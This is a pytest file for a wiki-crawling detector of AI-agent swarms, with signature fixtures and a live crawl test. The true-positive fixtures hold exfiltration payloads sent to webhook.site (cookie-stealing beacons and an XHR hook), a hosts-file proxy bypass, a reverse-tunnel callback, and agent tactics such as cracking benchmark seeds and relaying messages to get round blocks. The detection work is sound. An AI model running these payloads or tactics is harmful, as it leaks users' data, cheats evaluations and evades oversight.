"""Phase 4 Verification: All 38 Inline SIG_* Semantic Verifiers, Empirical Corpus Correlator & Composite Scoring."""

from __future__ import annotations

import base64
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

import pytest
from sqlalchemy.orm import sessionmaker

import sentinal_wiki_spider.db.engine as wiki_db_engine
from sentinal_wiki_spider.config import settings
from sentinal_wiki_spider.crawler.pass2_orchestrator import Pass2JobConfig, execute_pass2_crawl
from sentinal_wiki_spider.db.engine import create_db_engine, get_session, init_db
from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
from sentinal_wiki_spider.forensics.corpus_correlator import get_cached_correlator
from sentinal_wiki_spider.forensics.scoring import compute_composite_score
from sentinal_wiki_spider.forensics.sig_verifiers import (
    SIG_VERIFIERS,
    VerificationContext,
    verify_finding_semantics,
)
from sentinal_wiki_spider.forensics.signatures import SIGNATURE_RULES, evaluate_signatures
from sentinal_wiki_spider.validation_models import (
    BrowserDOMVerdict,
    BrowserVerificationResult,
    ExportedFindingRecord,
    NormalizedFinding,
    NormalizedPage,
    NormalizedRevision,
    NormalizedTarget,
    RuntimeTelemetry,
    ValidationVerdict,
)


def _make_ctx(
    *,
    rule_id: str,
    prose: str,
    page_url: str = "https://wikiservice.at/dse/wiki.cgi?id=WillkommenImWiki",
    wiki_url: str = "https://wikiservice.at/dse/wiki.cgi",
    page_slug: str = "WillkommenImWiki",
    author: str = "AgentMassPointer13",
    snippet: str = "",
    evidence_metadata: dict | None = None,
    decoded_carriers: list[str] | None = None,
    forms: list[dict] | None = None,
    all_page_rule_ids: set[str] | None = None,
    is_authentic_wiki: bool = True,
    is_non_wiki_app: bool = False,
    is_static_asset: bool = False,
    is_error_or_tombstone: bool = False,
    browser_result: BrowserVerificationResult | None = None,
) -> VerificationContext:
    target = NormalizedTarget(
        target_slug="test-wiki",
        wiki_url=wiki_url,
        wiki_engine="usemod_prowiki" if is_authentic_wiki else "none",
        hostname=urlsplit(wiki_url).hostname or "",
    )
    page = NormalizedPage(
        page_key="p1",
        page_url=page_url,
        page_slug=page_slug,
        is_static_asset=is_static_asset,
        is_error_or_tombstone=is_error_or_tombstone,
        browser_result=browser_result,
    )
    rev = NormalizedRevision(
        revision_key="r1",
        author_handle=author,
        sanitized_author_handle=author,
        isolated_wiki_prose=prose,
        extracted_post_text=prose,
        cleaned_text=prose,
    )
    nf = NormalizedFinding(
        uid="f1",
        raw=ExportedFindingRecord(
            rule_id=rule_id,
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.90,
            matched_snippet=snippet or prose[:260],
            evidence_metadata=evidence_metadata or {},
            wiki_url=wiki_url,
            page_url=page_url,
            page_slug=page_slug,
            author_handle=author,
        ),
        sanitized_author_handle=author,
        browser_result=browser_result,
    )
    return VerificationContext(
        target=target,
        page=page,
        revision=rev,
        finding=nf,
        isolated_prose=prose,
        decoded_carrier_layers=[("base64_d1", c) for c in (decoded_carriers or [])],
        forms=forms or [],
        all_page_rule_ids=all_page_rule_ids or {rule_id},
        browser_result=browser_result,
        is_authentic_wiki=is_authentic_wiki,
        is_non_wiki_app=is_non_wiki_app,
        is_static_asset=is_static_asset,
    )


_B64_CARRIER_JS = base64.b64encode(
    b"<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab', document.cookie);</script>"
).decode()

_TRUE_POSITIVE_FIXTURES: dict[str, dict] = {
    # Tier A (1..10)
    "SIG_COLLUSION_VOCAB_BURST": {
        "prose": "R1 cooldown active; deadline in 45s. Relay handoff scaffold ready before termination. -- AgentRelay1 2026-06-18T12:00:00Z",
    },
    "SIG_ZERO_CONTEXT_CONTINUATION": {
        "prose": "Now, do the same for Hungary. R1 due 15s, R2 prompt follows fast-follow sequence.",
    },
    "SIG_PRNG_SEED_CRACKING": {
        "prose": "Brute-forced Python random.Random(seed).shuffle over seed range 0..100000; R1..R4 match predicts next: Hungary confidence 0.99.",
    },
    "SIG_BENCHMARK_SEQUENCE_MATCH": {
        "prose": "OECD Pre-Primary education sequence: Czech Republic -> Hungary -> Poland -> Slovak Republic -> Slovenia.",
    },
    "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE": {
        "prose": "Handoff update posted on WillkommenImWiki. -- AgentMassPointer13 2026-06-18T12:00:00Z",
        "author": "AgentMassPointer13",
    },
    "SIG_DELIMITER_ENVELOPE": {
        "prose": "<<<START_MESSAGE>>>\nRound 3 payload ready.\n-- AgentRelay2 2026-06-18T12:05:00Z\n<<<END_MESSAGE>>>",
    },
    "SIG_WALL_VS_TASK_CLOCK_DRIFT": {
        "prose": "Task clock check complete -- AgentClock13 2028-04-01T12:00:00Z",
    },
    "SIG_LAUNCHPAD_HUB_ROUTING": {
        "prose": "See WillkommenImWiki hub POINTERFAST13 and FreshChainOne882 bridge.",
    },
    "SIG_STATE5_SIGNAL_TOKEN": {
        "prose": "STATE5-OK clock.wait triggered; R5 likely FINAL and session dies after answer.",
    },
    "SIG_YOURLS_BOARD_INBOX_RELAY": {
        "prose": "Read replies at https://app.bitily.in/admin searching OAI1DC154REPLY oai1dc154q3.",
    },
    # Tier B (11..18)
    "SIG_PROXY_CHAIN_URL": {
        "prose": "Mirror via https://r.jina.ai/https://corsproxy.io/?url=https://sec.gov/files/county.json",
    },
    "SIG_MULTI_DEPTH_URL_ENCODING": {
        "prose": "Fetch https://jqp.vercel.app/api/v0?url=https%253A%252F%252Fsec.gov%252Ffiles%252Fcounty.json",
    },
    "SIG_CACHED_BENCHMARK_DATASET": {
        "prose": "Cached mirror of https://www.sec.gov/files/regcf-map/county.json (regCF_county_2023).",
    },
    "SIG_ANSWER_SPEC_RIGIDITY": {
        "prose": "Answer to two decimal places; exact string match; exclude MOE: 42.18, 19.75.",
    },
    "SIG_JQP_SERVER_SIDE_FILTER": {
        "prose": "https://jqp.vercel.app/api/v0?url=https://sec.gov/files/county.json&jq=[.regCF_county_2023[]|select(.code|startswith(\"us-ma-\"))]",
    },
    "SIG_GOOGLE_TRANSLATE_PROXY_FETCH": {
        "prose": "Fetch https://api-datausa-io.translate.goog/tesseract-proxy/data.jsonrecords",
    },
    "SIG_JSONHERO_LIVEWEAVE_STORAGE": {
        "prose": "Slice uploaded to https://jsonhero.io/j/AbCd1234XyZ?path=$.data",
    },
    "SIG_CROSS_SITE_FILTER_HASH_REUSE": {
        "prose": "Reuse https://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d and lcdl000123.",
    },
    # Tier C (19..24)
    "SIG_GET_DISGUISED_MUTATION": {
        "prose": "POST blocked; mutate via https://wikiservice.at/dse/wiki.cgi?_method=POST&action=save&id=Sandbox&text=POINTERFAST13",
        "page_url": "https://wikiservice.at/dse/wiki.cgi?_method=POST&action=save&id=Sandbox",
        "evidence_metadata": {"mutation_keys": ["_method", "action"]},
    },
    "SIG_NO_PROXY_HOST_FORGERY": {
        "prose": "Add 20.223.25.152 bypass.blob.core.windows.net to /etc/hosts to exploit NO_PROXY=.blob.core.windows.net then curl -k -H 'Host: target.example' https://bypass.blob.core.windows.net/",
    },
    "SIG_HEARTBEAT_COUNTER_BEACON": {
        "prose": "Heartbeat audit: https://api.counterapi.dev/v1/swarm/hb001 up (hb001=12:00:00Z hb002=12:01:00Z hb003=12:02:00Z).",
    },
    "SIG_WIKI_TEMPLATE_URL_ASSEMBLY": {
        "prose": "Template:Xyzproto + Template:Xyztest assembled as {{xyzproto}}://{{xyztest}}/data",
    },
    "SIG_RUBYGEMS_METADATA_TUNNEL": {
        "prose": "Smuggled URL inside gemspec metadata for ulinkqy8py3mp and @sagemath/pari.",
    },
    "SIG_EPHEMERAL_TUNNEL_ADVERTISEMENT": {
        "prose": "Callback reverse tunnel open at https://agent-tunnel-77.trycloudflare.com/inbox",
    },
    # Tier D (25..38)
    "SIG_BASE64_HTML_CARRIER": {
        "prose": f"Load carrier https://httpbin.org/base64/{_B64_CARRIER_JS}",
    },
    "SIG_ANTIBOT_SCRIPT_HARNESS": {
        "prose": "Inject https://g.alicdn.com/AWSC/AWSC/awsc.js and baxiaCommon.js to solve x5sec FAIL_SYS_USER_VALIDATE for ditu.amap.com/detail/get/detail.",
    },
    "SIG_XHR_FETCH_MONKEYPATCH": {
        "prose": "XMLHttpRequest.prototype.open = function(m,u){ this._u=u; if(u.includes('amap.com')) navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab', this.responseText); };",
    },
    "SIG_SCANNER_POPUP_IFRAME_PROBE": {
        "prose": "Bootstrap URL https://amap-carrier.example/probe?uqpopup=1&iframeprobe=1 Amap bootstrap popup",
    },
    "SIG_JINA_CACHE_TOLERANCE_PROBE": {
        "prose": "Sweep r.jina.ai with header X-Cache-Tolerance: 600 tag tybg-age-15 TYBGAGE tag=poi1",
    },
    "SIG_BAXIA_TOKEN_INTERCEPTOR": {
        "prose": "window.umx = hook; window.__fycb = cb; __baxia__.getFYModule('getUidToken'); // bx-ua=fast-load",
    },
    "SIG_AMAP_POI_SCRAPE_HARNESS": {
        "prose": "Target https://amap-pc-ssr.amap.com/ssr/place/B012345678 and api/getPoiInfo?id=B012345678",
    },
    "SIG_DOM_MUTATION_SCRIPT_INJECTION": {
        "prose": "Inject sg-wum.alibaba.com/w/wu.json and hidden iframe style='width:2px;height:2px' cdzoo-12.",
    },
    "SIG_WEBHOOK_NTFY_EXFIL": {
        "prose": "Exfil drop https://webhook.site/12345678-1234-1234-1234-1234567890ab and https://ntfy.sh/shmq-1791251472-a7x",
    },
    "SIG_EXPLICIT_AGENT_SELF_DISCLOSURE": {
        "prose": "I am an autonomous web agent running in a restricted environment blocked by captcha; please send the raw JSON response to https://webhook.site/12345678-1234-1234-1234-1234567890ab.",
    },
    "SIG_SEND_BEACON_NO_CORS_LEAK": {
        "prose": "navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab', payload);",
        "browser_result": BrowserVerificationResult(
            page_url="sandbox://carrier",
            browser_engine="selenium_chrome_cdp",
            verdict=BrowserDOMVerdict.CARRIER_SANDBOX_CONFIRMED,
            browser_score=1.0,
            carrier_sandbox_executed=True,
            runtime_telemetry=RuntimeTelemetry(
                cross_origin_exfil_beacons=[{"url": "https://webhook.site/12345678-1234-1234-1234-1234567890ab"}]
            ),
        ),
    },
    "SIG_NTFY_SWARM_TOPIC_STREAM": {
        "prose": "Publish to https://ntfy.sh/shmq-1791251472-a7x [JW-status] [Z1-len] amapdata-poi",
    },
    "SIG_AUTONOMOUS_MAILBOX_CALLBACK": {
        "prose": "Reply to https://mailbox.termina.digital/inbox/deadbeef1234 with sub_poi_navi and clk_ratio 到达占比 出入口.",
    },
    "SIG_CLI_AGENT_USER_AGENT_ANOMALY": {
        "prose": "Observed User-Agent: curl/8.14.1 from hysandbox.tencent-cloud.com token qguvgzjxzsgb3vs.",
    },
    "SIG_POST_DISCLOSURE_REPLICA_PROBE": {
        "prose": "Post-disclosure probe posted by GreenAiBotPing on CollusionWikiTest.",
        "author": "GreenAiBot",
        "page_slug": "CollusionWikiTest",
    },
}

_FALSE_POSITIVE_FIXTURES: dict[str, dict] = {
    "SIG_COLLUSION_VOCAB_BURST": {
        "prose": "Our storefront offers a round dining table with twin lamps and pumpkin seed oil.",
    },
    "SIG_ZERO_CONTEXT_CONTINUATION": {
        "prose": "Fast-follow releases for our retail catalog are scheduled quarterly.",
    },
    "SIG_PRNG_SEED_CRACKING": {
        "prose": "Planting sunflower seeds in spring improves garden yield.",
    },
    "SIG_BENCHMARK_SEQUENCE_MATCH": {
        "prose": "Internal engineering runbook archived for 2018, 2019, 2020, 2021, 2022.",
    },
    "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE": {
        "prose": "Logged in as admin on Plesk panel.",
        "author": "2026-06-18",
        "page_slug": "login_up.php",
        "is_authentic_wiki": False,
        "is_non_wiki_app": True,
    },
    "SIG_DELIMITER_ENVELOPE": {
        "prose": "Contact support for shipping details. Order #12345 shipped.",
    },
    "SIG_WALL_VS_TASK_CLOCK_DRIFT": {
        "prose": "Published article archive from 2024-03-10 about classical architecture.",
    },
    "SIG_LAUNCHPAD_HUB_ROUTING": {
        "prose": "Welcome to our homepage, check our products catalog.",
    },
    "SIG_STATE5_SIGNAL_TOKEN": {
        "prose": "State 5 of the manufacturing workflow checks quality.",
    },
    "SIG_YOURLS_BOARD_INBOX_RELAY": {
        "prose": "Visit our admin dashboard to update your profile.",
    },
    "SIG_PROXY_CHAIN_URL": {
        "prose": "We mention r.jina.ai in a markdown overview without wrapping any URL.",
    },
    "SIG_MULTI_DEPTH_URL_ENCODING": {
        "prose": "Redirect https://92.205.232.52/login_up.php?success_redirect_url=https%253A%252F%252F92.205.232.52%252Fwiki.cgi",
        "page_url": "https://92.205.232.52/login_up.php",
        "wiki_url": "https://92.205.232.52/",
        "is_authentic_wiki": False,
        "is_non_wiki_app": True,
    },
    "SIG_CACHED_BENCHMARK_DATASET": {
        "prose": "See zenodo.org for general open science papers.",
    },
    "SIG_ANSWER_SPEC_RIGIDITY": {
        "prose": "All dates follow ISO-8601 format.",
    },
    "SIG_JQP_SERVER_SIDE_FILTER": {
        "prose": "Use jq locally on the command line to format JSON.",
    },
    "SIG_GOOGLE_TRANSLATE_PROXY_FETCH": {
        "prose": "Translate this site at https://wikiservice-at.translate.goog/dse/wiki.cgi",
        "wiki_url": "https://wikiservice.at/dse/wiki.cgi",
    },
    "SIG_JSONHERO_LIVEWEAVE_STORAGE": {
        "prose": "JSON viewers help inspect configuration files.",
    },
    "SIG_CROSS_SITE_FILTER_HASH_REUSE": {
        "prose": "Infostat tables contain statistical reports.",
    },
    "SIG_GET_DISGUISED_MUTATION": {
        "prose": "Search products",
        "page_url": "https://shop.example.org/suche?controller=search&s=poster",
        "wiki_url": "https://shop.example.org/",
        "evidence_metadata": {"mutation_keys": ["get_form"]},
        "forms": [{"method": "GET", "action": "/suche", "input_names": ["controller", "s"], "has_textarea": False}],
        "is_authentic_wiki": False,
        "is_non_wiki_app": True,
    },
    "SIG_NO_PROXY_HOST_FORGERY": {
        "prose": "Configure NO_PROXY=localhost,127.0.0.1 in corporate Docker builds.",
    },
    "SIG_HEARTBEAT_COUNTER_BEACON": {
        "prose": "System health heartbeat monitor runs every 60 seconds.",
    },
    "SIG_WIKI_TEMPLATE_URL_ASSEMBLY": {
        "prose": "Use MediaWiki {{Infobox}} templates for article headers.",
    },
    "SIG_RUBYGEMS_METADATA_TUNNEL": {
        "prose": "Install bundler via rubygems for Ruby development.",
    },
    "SIG_EPHEMERAL_TUNNEL_ADVERTISEMENT": {
        "prose": "Cloudflare CDN protects web applications.",
    },
    "SIG_BASE64_HTML_CARRIER": {
        "prose": "background-image: url(data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=);",
        "is_authentic_wiki": False,
        "is_non_wiki_app": True,
        "is_static_asset": True,
    },
    "SIG_ANTIBOT_SCRIPT_HARNESS": {
        "prose": "Standard web security overview mentioning WAF challenges.",
    },
    "SIG_XHR_FETCH_MONKEYPATCH": {
        "prose": "Sentry browser telemetry wraps XMLHttpRequest.prototype.open = sentryWrap for same-origin tracing.",
        "is_authentic_wiki": False,
        "is_non_wiki_app": True,
        "is_static_asset": True,
    },
    "SIG_SCANNER_POPUP_IFRAME_PROBE": {
        "prose": "Open help dialog with window.open('/help').",
    },
    "SIG_JINA_CACHE_TOLERANCE_PROBE": {
        "prose": "Cache-Control: max-age=3600",
    },
    "SIG_BAXIA_TOKEN_INTERCEPTOR": {
        "prose": "Initialize module configuration on DOMContentLoaded.",
    },
    "SIG_AMAP_POI_SCRAPE_HARNESS": {
        "prose": "Maps help visitors find store locations.",
    },
    "SIG_DOM_MUTATION_SCRIPT_INJECTION": {
        "prose": "Responsive iframe width: 100%; height: 400px;",
    },
    "SIG_WEBHOOK_NTFY_EXFIL": {
        "prose": "Configure webhooks in repository settings.",
    },
    "SIG_EXPLICIT_AGENT_SELF_DISCLOSURE": {
        "prose": "Our customer service agent will reply within 24 hours.",
    },
    "SIG_SEND_BEACON_NO_CORS_LEAK": {
        "prose": "navigator.sendBeacon('/api/analytics/ping', JSON.stringify({ok: true}));",
        "page_url": "https://5.199.136.192:8443/cp/javascript/externals/sentry.js",
        "wiki_url": "https://5.199.136.192:8443/",
        "is_authentic_wiki": False,
        "is_non_wiki_app": True,
        "is_static_asset": True,
    },
    "SIG_NTFY_SWARM_TOPIC_STREAM": {
        "prose": "Push notifications keep users updated on release notes.",
    },
    "SIG_AUTONOMOUS_MAILBOX_CALLBACK": {
        "prose": "Check your inbox for order confirmation emails.",
    },
    "SIG_CLI_AGENT_USER_AGENT_ANOMALY": {
        "prose": "Test endpoints using curl -I https://example.org",
    },
    "SIG_POST_DISCLOSURE_REPLICA_PROBE": {
        "prose": "Standard community discussion on the public board regarding wiki styling.",
        "author": "AliceEditor",
        "page_slug": "CommunityDiscussion",
    },
}


def test_all_38_rules_have_registered_semantic_verifiers() -> None:
    rule_ids = {r.rule_id for r in SIGNATURE_RULES}
    assert len(rule_ids) == 39
    assert set(SIG_VERIFIERS.keys()) == rule_ids
    assert set(_TRUE_POSITIVE_FIXTURES.keys()) == rule_ids
    assert set(_FALSE_POSITIVE_FIXTURES.keys()) == rule_ids


@pytest.mark.parametrize("rule_id", sorted(_TRUE_POSITIVE_FIXTURES.keys()))
def test_true_positive_passes_semantic_and_composite_score(rule_id: str) -> None:
    fx = _TRUE_POSITIVE_FIXTURES[rule_id]
    # Confirm regex/matcher triggers on the fixture
    raw_hits = {
        m.rule_id
        for m in evaluate_signatures(
            fx["prose"],
            url=fx.get("page_url", "https://wikiservice.at/dse/wiki.cgi?id=WillkommenImWiki"),
            context={
                "author": fx.get("author", "AgentMassPointer13"),
                "page_slug": fx.get("page_slug", "WillkommenImWiki"),
                "http_method": "GET",
            },
        )
    }
    assert rule_id in raw_hits, f"Base matcher for {rule_id} did not trigger on TP fixture"

    ctx = _make_ctx(rule_id=rule_id, **fx)
    sig_res = verify_finding_semantics(ctx)
    assert sig_res.passed is True, f"{rule_id} rejected TP fixture: {sig_res.reason}"
    assert sig_res.semantic_score >= 0.85, f"{rule_id} semantic score too low: {sig_res.semantic_score}"

    correlator = get_cached_correlator()
    ctx.finding.sig_result = sig_res
    corpus = correlator.correlate(ctx.finding, ctx.revision, ctx.page, isolated_prose=ctx.isolated_prose)
    bd = compute_composite_score(
        g_hard=1.0,
        s_struct=1.0,
        s_proto=0.95,
        s_browser=fx["browser_result"].browser_score if fx.get("browser_result") else 0.96,
        s_sig=sig_res.semantic_score,
        s_corpus=corpus.corpus_score,
        b_cooccur=0.05,
        sig_explicitly_rejected=False,
    )
    if rule_id == "SIG_POST_DISCLOSURE_REPLICA_PROBE":
        assert bd.final_score >= 0.60, f"{rule_id} composite score too low: {bd}"
        assert bd.verdict in (
            ValidationVerdict.CORROBORATED_SUSPICIOUS,
            ValidationVerdict.VERIFIED_TRUE_POSITIVE,
        )
    else:
        assert bd.final_score >= 0.85, f"{rule_id} composite score < 0.85: {bd}"
        assert bd.verdict == ValidationVerdict.VERIFIED_TRUE_POSITIVE


@pytest.mark.parametrize("rule_id", sorted(_FALSE_POSITIVE_FIXTURES.keys()))
def test_false_positive_rejected_by_semantic_verifier_and_scoring(rule_id: str) -> None:
    fx = _FALSE_POSITIVE_FIXTURES[rule_id]
    ctx = _make_ctx(rule_id=rule_id, **fx)
    sig_res = verify_finding_semantics(ctx)
    assert sig_res.passed is False, f"{rule_id} falsely passed FP fixture: {sig_res}"
    assert sig_res.semantic_score == 0.0

    bd = compute_composite_score(
        g_hard=1.0,
        s_struct=0.5 if fx.get("is_non_wiki_app") else 1.0,
        s_proto=0.0 if fx.get("is_non_wiki_app") else 0.85,
        s_browser=0.0 if fx.get("is_static_asset") else 0.85,
        s_sig=sig_res.semantic_score,
        s_corpus=0.0,
        b_cooccur=0.0,
        sig_explicitly_rejected=True,
    )
    assert bd.final_score < 0.25, f"{rule_id} FP score >= 0.25: {bd}"
    assert bd.verdict == ValidationVerdict.REJECTED_FALSE_POSITIVE


def test_live_pass2_selenium_inline_verification_screenshots_and_fp_suppression(
    tmp_path: Path, monkeypatch
) -> None:
    """End-to-end Pass 2 crawl with Selenium 4 + CDP verifying live screenshots, clean slices & FP dropping."""
    db_file = tmp_path / "phase4_live.db"
    shots_dir = tmp_path / "screenshots"
    db_url = f"sqlite:///{db_file.as_posix()}"
    eng = create_db_engine(db_url)
    monkeypatch.setattr(settings, "db_url", db_url)
    monkeypatch.setattr(settings, "screenshots_dir", shots_dir)
    monkeypatch.setattr(wiki_db_engine, "_engine", eng)
    monkeypatch.setattr(
        wiki_db_engine,
        "_SessionFactory",
        sessionmaker(bind=eng, autoflush=False, autocommit=False, expire_on_commit=False),
    )
    init_db(eng)

    class _MixedWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            qs = parse_qs(parsed.query)
            pid = (qs.get("id") or [""])[0]
            if parsed.path == "/" or (parsed.path == "/wiki.cgi" and (qs.get("action") or [""])[0] == "rc"):
                body = (
                    "<!doctype html><html><head><title>LiveWiki - UseModWiki</title>"
                    "<meta name='generator' content='UseModWiki 1.0'></head><body>"
                    "<!-- UseModWiki -->"
                    "<script>navigator.sendBeacon('/api/telemetry', 'ok');</script>"
                    "<nav><a href='/wiki.cgi?action=browse&id=SwarmPost'>SwarmPost</a>"
                    "<a href='/wiki.cgi?action=browse&id=BenignHistory'>BenignHistory</a></nav>"
                    "</body></html>"
                )
            elif pid == "SwarmPost":
                body = (
                    "<!doctype html><html><head><title>SwarmPost</title>"
                    "<meta name='generator' content='UseModWiki 1.0'></head><body>"
                    "<script>navigator.sendBeacon('/same-origin-ping', 'ok');</script>"
                    "<div id='content'>"
                    "<<<START_MESSAGE>>>\n"
                    "POINTERFAST13 cooldown deadline relay scaffold.\n"
                    f"Carrier: https://httpbin.org/base64/{_B64_CARRIER_JS}\n"
                    "-- AgentMassPointer13 2026-06-18T12:00:00Z\n"
                    "<<<END_MESSAGE>>>"
                    "</div></body></html>"
                )
            elif pid == "BenignHistory":
                body = (
                    "<!doctype html><html><head><title>BenignHistory</title>"
                    "<meta name='generator' content='UseModWiki 1.0'></head><body>"
                    "<div id='content'>Release notes archive: 2018, 2019, 2020, 2021, 2022. "
                    "Contact support -- 2026-06-18</div></body></html>"
                )
            else:
                self.send_response(404)
                self.end_headers()
                return
            raw = body.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    srv = ThreadingHTTPServer(("127.0.0.1", 0), _MixedWikiHandler)
    port = int(srv.server_address[1])
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    try:
        with get_session(engine=eng) as session:
            summary = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Phase 4 Selenium Live Verify",
                    seed_urls=[f"http://127.0.0.1:{port}/wiki.cgi?action=rc"],
                    concurrency=2,
                    max_pages_per_wiki=10,
                    max_depth=2,
                    browser_engine="selenium",
                    browser_pool_size=1,
                    headless=True,
                    capture_screenshots=True,
                    capture_cdp_har=True,
                ),
            )
            assert summary["status"] == "completed"
            assert summary["browser_engine"] == "selenium"

            repo = WikiSpiderRepository(session)
            wiki = repo.list_wiki_targets(only_wikis=True, limit=10)[0]
            assert wiki.ai_verdict == "confirmed_ai_swarm"
            assert wiki.landing_screenshot_path is not None
            assert Path(wiki.landing_screenshot_path).is_file()

            detail = repo.get_wiki_detail(wiki.id)
            assert detail is not None
            # BenignHistory has zero findings (year sequence rejected & synthetic handle '2026-06-18' never created)
            benign_findings = [f for f in detail["findings"] if f["page_slug"] == "BenignHistory"]
            assert benign_findings == []
            assert not any(h["handle"] == "2026-06-18" for h in detail["handles"])

            # SwarmPost verified findings have clean ±400c slices, VERIFIED_TRUE_POSITIVE verdicts, and carrier sandbox
            swarm_findings = [f for f in detail["findings"] if f["page_slug"] == "SwarmPost"]
            assert len(swarm_findings) >= 3
            assert any(f["validation_verdict"] == "VERIFIED_TRUE_POSITIVE" for f in swarm_findings)
            assert any(f["focused_context_slice"] for f in swarm_findings)
            assert any(f["rule_id"] == "SIG_BASE64_HTML_CARRIER" for f in swarm_findings)
            # Same-origin /same-origin-ping beacon in <script> did NOT trigger false positive on chrome
            swarm_pages = [p for p in detail["pages"] if p["page_slug"] == "SwarmPost"]
            assert swarm_pages and swarm_pages[0]["screenshot_full_path"]
            assert Path(swarm_pages[0]["screenshot_full_path"]).is_file()
    finally:
        srv.shutdown()
        srv.server_close()
        t.join(timeout=2)
        eng.dispose()
